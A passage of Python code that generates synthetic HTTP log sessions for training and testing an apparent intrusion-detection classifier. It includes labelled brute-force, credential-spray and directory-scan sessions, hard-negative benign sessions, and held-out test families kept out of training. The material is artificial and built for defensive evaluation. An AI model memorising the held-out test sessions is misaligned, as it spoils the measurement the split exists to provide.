                    "auth_bruteforce_abuse",
                )
                for _ in range(n_attempts)
            ]
            _run_session("auth_bruteforce_abuse", "syn_sess:auth_fast_credential_stuffing", ev1)

            # 2. WebDAV auth spray (401/403 burst)
            n_dav = rng.randint(8, 16)
            ev2 = [
                (
                    rng.uniform(0.5, 3.0),
                    rng.choice(("PROPFIND", "GET", "PUT")),
                    f"{dav_root}/",
                    rng.choice((401, 403)),
                    210,
                    "-",
                    ua_atk,
                    "auth_bruteforce_abuse",
                )
                for _ in range(n_dav)
            ]
            _run_session("auth_bruteforce_abuse", "syn_sess:auth_webdav_spray", ev2)

            # 3. Scanner 404 directory-sweep burst
            n_scan = rng.randint(10, 18)
            ev3 = [
                (
                    rng.uniform(0.2, 1.5),
                    "GET",
                    f"/probe-dir-{i}",
                    404,
                    160,
                    "-",
                    ua_atk,
                    "recon_scanner",
                )
                for i in range(n_scan)
            ]
            _run_session("recon_scanner", "syn_sess:recon_dir_burst", ev3)

            # 4-6. Hard-negative benign sessions (train)
            ev_b1 = [
                (0.1, "GET", "/", 200, 21000, "-", ua_ok, "benign"),
                (0.2, "GET", "/css/custom.css", 200, 3200, self_ref, ua_ok, "benign"),
                (0.2, "GET", "/favicon.ico", 200, 4286, self_ref, ua_ok, "benign"),
                (0.3, "GET", "/blog/", 200, 18000, self_ref, ua_ok, "benign"),
                (0.3, "GET", "/images/", 403, 150, self_ref, ua_ok, "benign"),
                (0.4, "GET", "/blog/missing-img.png", 404, 162, self_ref, ua_ok, "benign"),
                (0.5, "GET", "/tags/", 200, 14000, self_ref, ua_ok, "benign"),
                (0.5, "GET", "/photos/", 200, 18200, self_ref, ua_ok, "benign"),
            ]
            _run_session("benign", "syn_sess:benign_page_asset_burst_train", ev_b1)

            ev_b2 = [
                (1.0, "POST", f"{rss_root}/accounts/ClientLogin", 401, 180, "-", ua_ok, "benign"),
                (12.0, "POST", f"{rss_root}/accounts/ClientLogin", 401, 180, "-", ua_ok, "benign"),
                (9.0, "POST", f"{rss_root}/accounts/ClientLogin", 200, 420, "-", ua_ok, "benign"),
                (1.0, "PUT", f"{rss_root}/v1/entries", 204, 0, "-", ua_ok, "benign"),
                (2.0, "GET", f"{rss_root}/v1/entries/42/fetch-content", 500, 90, "-", ua_ok, "benign"),
            ]
            _run_session("benign", "syn_sess:benign_rss_sync_train", ev_b2)

            ev_b3 = [
                (0.5, "OPTIONS", f"{dav_root}/", 200, 0, "-", ua_ok, "benign"),
                (0.5, "PROPFIND", f"{dav_root}/", 207, 4200, "-", ua_ok, "benign"),
                (1.0, "PUT", f"{dav_root}/notes.md", 204, 0, "-", ua_ok, "benign"),
                (1.0, "MOVE", f"{dav_root}/notes.md", 204, 0, "-", ua_ok, "benign"),
            ]
            _run_session("benign", "syn_sess:benign_webdav_sync_train", ev_b3)
        else:
            # Held-out TEST session families (never seen in training)
            # 1. Slow-and-low staggered backoff brute force (~4-5s apart within 60s window)
            ev_t1 = [
                (
                    rng.uniform(2.5, 4.5),
                    "POST",
                    "/login",
                    401,
                    190,
                    "-",
                    ua_atk,
                    "auth_bruteforce_abuse",
                )
                for _ in range(11)
            ]
            _run_session("auth_bruteforce_abuse", "syn_sess:auth_slow_retry_backoff", ev_t1)

            # 2. Mixed benign browsing preamble -> sudden auth brute-force burst
            ev_t2 = [
                (1.0, "GET", "/", 200, 21000, "-", ua_ok, "benign"),
                (2.0, "GET", "/blog/", 200, 18000, self_ref, ua_ok, "benign"),
                (1.5, "GET", "/about/", 200, 9000, self_ref, ua_ok, "benign"),
            ] + [
                (
                    rng.uniform(0.5, 2.0),
                    "POST",
                    f"{rss_root}/accounts/ClientLogin",
                    401,
                    180,
                    "-",
                    ua_ok,
                    "auth_bruteforce_abuse",
                )
                for _ in range(9)
            ]
            _run_session("auth_bruteforce_abuse", "syn_sess:auth_mixed_benign_then_burst", ev_t2)

            # 3. Auth brute-force ending in HTTP 200 credential compromise!
            ev_t3 = [
                (
                    rng.uniform(0.4, 1.5),
                    "PROPFIND",
                    f"{dav_root}/",
                    401,
                    195,
                    "-",
                    ua_atk,
                    "auth_bruteforce_abuse",
                )
                for _ in range(8)
            ] + [
                (0.8, "PROPFIND", f"{dav_root}/", 200, 3800, "-", ua_atk, "auth_bruteforce_abuse"),
            ]
            _run_session(
                "auth_bruteforce_abuse", "syn_sess:auth_burst_then_200_compromise", ev_t3
            )

            # 4. Mixed NAT IP: benign browsing + 404 directory scan
            ev_t4 = [
                (1.0, "GET", "/", 200, 21000, "-", ua_ok, "benign"),
                (1.0, "GET", "/blog/", 200, 18000, self_ref, ua_ok, "benign"),
            ] + [
                (0.4, "GET", f"/hidden-endpoint-{i}", 404, 160, "-", ua_atk, "recon_scanner")
                for i in range(10)
            ]
            _run_session("recon_scanner", "syn_sess:recon_mixed_nat_burst", ev_t4)

            # 5-7. Hard-negative benign sessions (held-out test)
            ev_tb1 = [
                (0.1, "GET", "/", 200, 21000, "-", ua_ok, "benign"),
                (0.1, "GET", "/css/main.css", 200, 4100, self_ref, ua_ok, "benign"),
                (0.1, "GET", "/images/hero.jpg", 200, 95000, self_ref, ua_ok, "benign"),
                (0.2, "GET", "/images/old.jpg", 404, 162, self_ref, ua_ok, "benign"),
                (0.2, "GET", "/images/", 403, 150, self_ref, ua_ok, "benign"),
                (0.3, "GET", "/blog/index.xml", 200, 120000, "-", ua_ok, "benign"),
                (0.3, "GET", "/robots.txt", 200, 120, "-", ua_ok, "benign"),
                (0.4, "GET", "/sitemap.xml", 200, 4800, "-", ua_ok, "benign"),
            ]
            _run_session("benign", "syn_sess:benign_page_asset_burst_test", ev_tb1)

            ev_tb2 = [
                (1.0, "POST", f"{rss_root}/accounts/ClientLogin", 401, 180, "-", ua_ok, "benign"),
                (8.0, "POST", f"{rss_root}/accounts/ClientLogin", 200, 420, "-", ua_ok, "benign"),
                (1.0, "GET", f"{rss_root}/v1/entries", 200, 8200, "-", ua_ok, "benign"),
                (2.0, "PUT", f"{rss_root}/v1/entries", 204, 0, "-", ua_ok, "benign"),
                (2.0, "POST", f"{rss_root}//reader/api/0/subscription/quickadd", 500, 90, "-", ua_ok, "benign"),
            ]
            _run_session("benign", "syn_sess:benign_rss_sync_test", ev_tb2)

            ev_tb3 = [
                (0.4, "OPTIONS", f"{dav_root}/", 200, 0, "-", ua_ok, "benign"),
                (0.4, "PROPFIND", f"{dav_root}/docs/", 207, 3500, "-", ua_ok, "benign"),
                (0.8, "PUT", f"{dav_root}/docs/draft.md", 204, 0, "-", ua_ok, "benign"),
                (0.8, "DELETE", f"{dav_root}/docs/old.md", 204, 0, "-", ua_ok, "benign"),
            ]
            _run_session("benign", "syn_sess:benign_webdav_sync_test", ev_tb3)

    return examples
